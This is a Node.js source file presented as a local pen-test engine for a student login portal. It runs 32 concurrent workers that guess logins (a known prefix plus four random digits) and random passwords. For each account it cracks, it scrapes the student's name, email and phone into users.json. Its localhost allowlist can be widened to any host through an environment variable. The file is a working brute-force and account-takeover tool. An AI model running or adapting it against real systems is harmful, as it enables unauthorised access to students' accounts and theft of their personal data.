// engine.js - local pen-test engine.
// Reads the credential format from creds.json. Generates candidates with the
// login prefix from creds.json plus 4 random digits, and a random password
// with the same length and type as the password in creds.json. Tests each one
// against <target>/login?login=...&password=... on a local target only.
// Every credential that the portal accepts is saved in users.json.
//
// Usage: node engine.js [--target http://localhost:3000] [--events]

const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');

const PORT = Number(process.env.PORT) || (process.env.FLY_APP_NAME ? 8080 : 3000);
const args = process.argv.slice(2);
const argValue = (name) => {
  const i = args.indexOf(name);
  return i !== -1 && args[i + 1] ? args[i + 1] : '';
};
const eventsMode = args.includes('--events');
const DEFAULT_TARGET = `http://localhost:${PORT}`;
const PORTAL_BASE = (argValue('--target') || process.env.TARGET_URL || DEFAULT_TARGET).replace(
  /\/+$/,
  ''
);
function isAllowedHost(hostname) {
  const h = String(hostname || '').toLowerCase().replace(/^\[|\]$/g, '');
  const local = ['localhost', '127.0.0.1', '::1', '0.0.0.0'];
  const extra = String(process.env.ALLOWED_TARGET_HOSTS || '')
    .split(',')
    .map((x) => x.trim().toLowerCase().replace(/^\[|\]$/g, ''))
    .filter(Boolean);
  return local.includes(h) || extra.includes(h);
}

function loginEndpoint(base) {
  const clean = base.replace(/\/+$/, '');
  return /\/login$/i.test(clean) ? clean : `${clean}/login`;
}

const LOGIN_URL = loginEndpoint(PORTAL_BASE);
const CREDS_FILE = path.join(__dirname, 'creds.json');
const USERS_FILE = path.join(__dirname, 'users.json');

const WORKERS = 32;
const REPORT_MS = 2000;

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function emit(type, data) {
  if (!eventsMode) return;
  try {
    fs.writeSync(1, 'EVENT ' + JSON.stringify({ type, ...data }) + '\n');
  } catch {
    // Ignore write errors on a closed pipe.
  }
}

function readUsers() {
  const data = JSON.parse(fs.readFileSync(USERS_FILE, 'utf8'));
  return Array.isArray(data) ? data : [data];
}

function decodeEntities(text) {
  return text
    .replace(/&amp;/g, '&')
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&quot;/g, '"')
    .replace(/&#39;|&#x27;/g, "'")
    .replace(/&nbsp;/g, ' ')
    .trim();
}

function tableField(html, label) {
  const re = new RegExp(
    `class="fieldname"[^>]*>\\s*${label}:?\\s*</td>\\s*<td[^>]*>([\\s\\S]*?)</td>`,
    'i'
  );
  const match = html.match(re);
  if (!match) return '';
  return decodeEntities(match[1].replace(/<[^>]*>/g, ' ')).replace(/\s+/g, ' ').trim();
}

const creds = JSON.parse(fs.readFileSync(CREDS_FILE, 'utf8'));
const template = String(creds.password || '');
const numeric = template.length > 0 && /^\d+$/.test(template);
const passwordLength = template.length || 6;
const guessesPerTarget = numeric ? 10 ** passwordLength : 100000;

// Login format: keep the prefix before the last 4 characters of creds.login
// (for "D1023983" this is "D102") and generate 4 random digits.
const LOGIN_SUFFIX_LENGTH = 4;
const LOGIN_PREFIX = String(creds.login || '').slice(0, -LOGIN_SUFFIX_LENGTH);
const LOGIN_SPACE = 10 ** LOGIN_SUFFIX_LENGTH;

function randomDigits(count) {
  let out = '';
  for (let i = 0; i < count; i++) out += crypto.randomInt(0, 10);
  return out;
}

function passwordForGuess() {
  if (numeric) return randomDigits(passwordLength);
  const alphabet = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let out = '';
  for (let i = 0; i < passwordLength; i++) out += alphabet[crypto.randomInt(0, alphabet.length)];
  return out;
}

async function tryLogin(login, password) {
  try {
    const url = `${LOGIN_URL}?login=${encodeURIComponent(login)}&password=${encodeURIComponent(
      password
    )}`;
    const res = await fetch(url, { method: 'GET', redirect: 'manual' });
    const cookies = res.headers.getSetCookie ? res.headers.getSetCookie() : [];
    const session = cookies.find((c) => c.startsWith('mock_session='));
    const contentType = (res.headers.get('content-type') || '').toLowerCase();

    if (contentType.includes('application/json')) {
      let data = {};
      try {
        data = await res.json();
      } catch {
        data = {};
      }
      const ok = res.status === 200 && (data.ok === true || data.success === true);
      return { ok, cookie: session ? session.split(';')[0] : '', profile: ok ? data : null };
    }

    const text = await res.text();
    const ok =
      res.status === 200 && Boolean(session) && text.includes('You logged in as a student.');
    return { ok, cookie: session ? session.split(';')[0] : '' };
  } catch (err) {
    return { ok: false, offline: true, error: err.message };
  }
}

async function fetchProfile(login, cookie) {
  const base = `${PORTAL_BASE}/portal/students/${encodeURIComponent(login)}`;
  const out = {};
  try {
    const p = await fetch(`${base}/edit_personal`, { headers: { Cookie: cookie } });
    const html = (await p.text()).replace(/\s+/g, ' ');
    const match = html.match(/\/students\/[^/]+\/index"[^>]*>([^<]+)</);
    if (match) out.fullName = decodeEntities(match[1]);

    const h = await fetch(`${base}/index`, { headers: { Cookie: cookie } });
    const home = (await h.text()).replace(/\s+/g, ' ');
    out.email = tableField(home, 'Email');
    out.phone = tableField(home, 'Phone');
  } catch {
    // Profile details are optional. The login and password are still saved.
  }
  return out;
}

// Save a working credential in users.json (update the record or add a new one).
function saveFound(login, password, profile) {
  const list = readUsers();
  const target = login.toLowerCase();
  let user = list.find((u) => String(u.login || '').toLowerCase() === target);
  if (!user) {
    user = { login, password };
    list.push(user);
  }
  user.login = user.login || login;
  user.password = password;
  if (profile.fullName) user.fullName = profile.fullName;
  if (profile.email) user.email = profile.email;
  if (profile.phone) user.phone = profile.phone;
  user.cracked = true;
  user.crackedAt = new Date().toISOString();
  fs.writeFileSync(USERS_FILE, JSON.stringify(list, null, 2) + '\n');
  return user;
}

let guessNumber = 0;
let attempts = 0;
let hits = 0;
let offlineRetries = 0;
let stopping = false;
let startedAt = Date.now();
let passNumber = 1;
let currentLogin = '';
let currentLoginNumber = 0;
const foundLogins = new Set();

function nextCandidate() {
  let number = 0;
  let login = '';
  do {
    number = crypto.randomInt(0, LOGIN_SPACE);
    login = LOGIN_PREFIX + String(number).padStart(LOGIN_SUFFIX_LENGTH, '0');
  } while (foundLogins.has(login.toLowerCase()));
  currentLogin = login;
  currentLoginNumber = number;
  return { login, password: passwordForGuess(), number };
}

async function worker() {
  while (!stopping) {
    const candidate = nextCandidate();

    attempts++;
    guessNumber++;
    const result = await tryLogin(candidate.login, candidate.password);

    if (result.offline) {
      offlineRetries++;
      await sleep(500);
      continue;
    }

    if (result.ok) {
      hits++;
      foundLogins.add(candidate.login.toLowerCase());
      const profile = result.profile
        ? {
            fullName: result.profile.fullName || '',
            email: result.profile.email || '',
            phone: result.profile.phone || '',
          }
        : await fetchProfile(candidate.login, result.cookie);
      const saved = saveFound(candidate.login, candidate.password, profile);
      const at = saved.crackedAt || new Date().toISOString();
      console.log(
        `\nFOUND ${saved.login || candidate.login} : ${candidate.password} -> saved to users.json (${saved.fullName || 'no name'}) [hit #${hits}]`
      );
      emit('hit', {
        login: saved.login || candidate.login,
        password: candidate.password,
        fullName: saved.fullName || '',
        email: saved.email || '',
        phone: saved.phone || '',
        at,
        attempts,
        hits,
      });
    }

    if (guessNumber >= guessesPerTarget) {
      guessNumber = 0;
      passNumber++;
      emit('pass', { pass: passNumber, targetCount: LOGIN_SPACE });
    }
  }
}

function report() {
  const seconds = Math.max(1, (Date.now() - startedAt) / 1000);
  const rate = Math.round(attempts / seconds);
  const current = currentLogin || '-';

  emit('progress', {
    attempts,
    rate,
    target: current,
    guess: guessNumber,
    span: guessesPerTarget,
    targetIndex: currentLogin ? currentLoginNumber + 1 : 0,
    targetCount: LOGIN_SPACE,
    hits,
    offlineRetries,
    pass: passNumber,
  });

  if (eventsMode) return;

  const parts = [
    `attempts ${attempts.toLocaleString('en-US')}`,
    `rate ${rate.toLocaleString('en-US')}/s`,
    `target ${current}`,
    `guess ${guessNumber.toLocaleString('en-US')}`,
    `hits ${hits}`,
  ];
  if (offlineRetries > 0) parts.push(`offline retries ${offlineRetries}`);
  console.log('[' + parts.join(' | ') + ']');
}

async function main() {
  if (!creds.login || !creds.password) {
    console.error('creds.json must contain "login" and "password".');
    process.exit(1);
  }

  let targetUrl;
  try {
    targetUrl = new URL(LOGIN_URL);
  } catch {
    console.error(`Invalid target URL: ${LOGIN_URL}`);
    process.exit(1);
  }
  if (!isAllowedHost(targetUrl.hostname)) {
    console.error(
      'This target is not allowed. Use a local address, or add the host to ALLOWED_TARGET_HOSTS.'
    );
    process.exit(1);
  }

  let loginStatus = 0;
  try {
    const probe = await fetch(LOGIN_URL);
    loginStatus = probe.status;
    await probe.text();
  } catch {
    console.error(`Cannot reach the target at ${LOGIN_URL}.`);
    console.error('Start the server first (npm start), or edit the target URL.');
    process.exit(1);
  }

  console.log('Pen-test engine');
  console.log(`Login URL     : ${LOGIN_URL}?login=...&password=...`);
  console.log(`Login format  : ${LOGIN_PREFIX} + ${LOGIN_SUFFIX_LENGTH} random digits`);
  console.log(
    `Password      : ${numeric ? `${passwordLength} random digits` : `${passwordLength} random characters`}, ${guessesPerTarget.toLocaleString('en-US')} guesses per pass`
  );
  console.log(`Workers       : ${WORKERS}`);
  console.log('Press Ctrl+C to stop.\n');

  if (loginStatus === 404) {
    console.log(`WARNING: GET ${LOGIN_URL} returned 404. Check the target URL and login path.`);
  }

  emit('start', {
    target: LOGIN_URL,
    logins: LOGIN_SPACE,
    span: guessesPerTarget,
    workers: WORKERS,
  });

  const sanity = await tryLogin(creds.login, creds.password);
  if (sanity.ok) {
    console.log(`Own creds OK: ${creds.login} logged in to the local portal.`);
  } else {
    console.log(`WARNING: own creds (${creds.login}) were rejected by the local portal.`);
  }

  startedAt = Date.now();
  const timer = setInterval(report, REPORT_MS);

  passNumber = 1;
  guessNumber = 0;
  console.log(`\nPass ${passNumber}: ${LOGIN_PREFIX} + ${LOGIN_SUFFIX_LENGTH} random digits.`);
  emit('pass', { pass: passNumber, targetCount: LOGIN_SPACE });
  await Promise.all(Array.from({ length: WORKERS }, () => worker()));

  clearInterval(timer);
}

process.on('SIGINT', () => {
  stopping = true;
  emit('stopped', { attempts, hits });
  console.log(`\nStopped. Attempts: ${attempts.toLocaleString('en-US')}. Hits saved: ${hits}.`);
  process.exit(0);
});

main().catch((err) => {
  console.error('Engine error:', err.message);
  process.exit(1);
});
